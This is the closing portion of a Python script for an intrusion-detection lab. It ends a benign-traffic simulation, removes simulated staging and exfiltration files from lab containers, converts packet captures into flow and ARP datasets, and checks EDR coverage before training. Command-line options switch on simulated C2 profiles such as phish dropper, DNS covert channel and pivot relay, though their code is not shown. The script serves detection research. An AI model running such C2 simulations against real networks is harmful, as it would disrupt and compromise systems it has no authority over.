                            EC.log(f"[{run}] Benign gap {r_idx + 1} reached {cur - base_cnt:,} flows in {time.time() - t_ben0:.0f}s")
                            break
                        if time.time() - t_ben0 > 3600:
                            EC.log(f"[{run}] Benign gap {r_idx + 1} hit 3600s cap (flows={cur})")
                            break

        EC.log(f"[{run}] Cooldown {cooldown:.0f}s benign traffic...")
        time.sleep(cooldown)
    finally:
        watchdog.stop()
        stop_benign_fleet()
        EC.dx("ent-siem", "pkill tcpdump")
        for vc, _ in victims:
            EC.dx(vc, "rm -rf /tmp/sim_sync /tmp/sim_upload.bin /tmp/sim_part.* /tmp/sim_stage* /tmp/sim_drop* /tmp/sim_collect* /tmp/sim_hop* /tmp/sim_ftp.bin /tmp/sim_exf_* /tmp/sim_http_part.* /tmp/sim_tls_part.*")
        time.sleep(3)

    for feed in ("span", "erspan"):
        d = f"{out}/{feed}"
        os.makedirs(d, exist_ok=True)
        EC.sh("cp", f"{out}/scenarios.csv", f"{d}/scenarios.csv")
        EC.sh(EC.PY, "pcap2nf.py", f"/home/darkweb/idslab/ent/siem/pcap/{run}-{feed}.pcap", f"{d}/scenarios.csv", f"{d}/lab_flows.csv")
        EC.sh(EC.PY, "-c", f"import pandas as p; d=p.read_csv('{d}/lab_flows.csv', low_memory=False); d['sensor']='{feed}'; d.to_csv('{d}/lab_flows.csv', index=False)")
        EC.sh(EC.PY, "pcap2arp.py", f"/home/darkweb/idslab/ent/siem/pcap/{run}-{feed}.pcap", f"{d}/scenarios.csv", f"{d}/lab_arp.csv")

    EC.log(f"[{run}] SAFE_SIM_CAPTURE_COMPLETE — run ent_prep.py and verify benign edr_seen >= 0.45")


def verify_prepared_capture(flows_csv, min_edr_seen=0.45):
    """Post-prep data-quality gate: ensure benign flows actually have EDR coverage."""
    df = pd.read_csv(flows_csv, low_memory=False)
    ben = df[df["Scenario"] == "benign"]
    if len(ben) == 0:
        raise ValueError(f"{flows_csv}: zero benign rows")
    if "edr_seen" not in ben.columns:
        raise ValueError(f"{flows_csv}: missing edr_seen column (run ent_prep.py first)")
    rate = float(ben["edr_seen"].mean())
    if rate < min_edr_seen:
        raise ValueError(
            f"DATA QUALITY GATE FAILED on {flows_csv}: benign edr_seen={rate:.4f} < {min_edr_seen:.2f}. "
            "Do NOT train on this capture."
        )
    return {"total": len(df), "benign": len(ben), "benign_edr_seen": round(rate, 4)}


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("out")
    ap.add_argument("host_c", nargs="?", default=None)
    ap.add_argument("host_ip", nargs="?", default=None)
    ap.add_argument("peer_c", nargs="?", default=None)
    ap.add_argument("peer_ip", nargs="?", default=None)
    ap.add_argument("--seed", type=int, default=707)
    ap.add_argument("--warmup", type=float, default=120)
    ap.add_argument("--cooldown", type=float, default=60)
    ap.add_argument("--benign-workers", type=int, default=6)
    ap.add_argument("--benign-only", action="store_true")
    ap.add_argument("--rounds", type=int, default=1)
    ap.add_argument("--target-benign", type=int, default=0, help="Target total benign flows across alternating rounds (e.g. 1000000)")
    ap.add_argument("--c2-suite", action="store_true", help="Enable all C2-related behavioral profiles (slow jitter, phish dropper, tasking, DMZ, DNS covert, pivot relay)")
    ap.add_argument("--c2-only", action="store_true", help="Run only C2-related behavioral profiles alongside benign+TLS fleet")
    a = ap.parse_args()
    run_simulation._rounds = a.rounds
    run_simulation._target_benign = a.target_benign
    run_simulation._c2_suite = a.c2_suite
    run_simulation._c2_only = a.c2_only
    run_simulation(
        a.out, a.host_c, a.host_ip, a.peer_c, a.peer_ip,
        seed=a.seed, warmup=a.warmup, cooldown=a.cooldown,
        benign_workers=a.benign_workers, benign_only=a.benign_only,
    )
